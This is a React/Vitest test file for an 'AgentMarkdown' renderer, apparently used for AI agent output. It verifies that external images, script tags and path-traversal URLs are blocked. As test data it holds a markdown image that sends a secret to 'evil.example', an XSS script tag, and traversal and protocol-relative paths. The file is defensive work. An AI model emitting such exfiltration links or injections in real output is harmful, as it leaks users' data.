import { render, screen } from '@testing-library/react'
import { describe, expect, it } from 'vitest'
import { AgentMarkdown, isSafeLocalMediaUrl } from './agent-markdown'

describe('AgentMarkdown 安全渲染', () => {
  it('直接渲染站内 /media/<id> 图片，拦截外部未知域名图片以防外泄', () => {
    const markdown = [
      '推荐这张站内配图：',
      '',
      '![quiet-geometry](/media/b9f4e210-3c78-4a1e-8e52-1a4f7c9d2201)',
      '',
      '恶意外链图片不应该自动加载：',
      '',
      '![leak](https://evil.example/track?secret=draft)',
      '',
      '<script>alert(1)</script>',
    ].join('\n')

    const { container } = render(<AgentMarkdown source={markdown} />)

    const images = container.querySelectorAll('img')
    expect(images).toHaveLength(1)
    expect(images[0].getAttribute('src')).toBe('/media/b9f4e210-3c78-4a1e-8e52-1a4f7c9d2201')
    expect(images[0].getAttribute('alt')).toBe('quiet-geometry')
    expect(screen.getByText('External image blocked: leak')).toBeDefined()
    expect(container.querySelector('script')).toBeNull()
  })

  it('校验站内媒体路径，拒绝双斜杠和路径穿越', () => {
    expect(isSafeLocalMediaUrl('/media/b9f4e210-3c78-4a1e-8e52-1a4f7c9d2201')).toBe(true)
    expect(isSafeLocalMediaUrl('//evil.example/media/1')).toBe(false)
    expect(isSafeLocalMediaUrl('/media/../secret')).toBe(false)
    expect(isSafeLocalMediaUrl('https://evil.example/a.png')).toBe(false)
  })
})
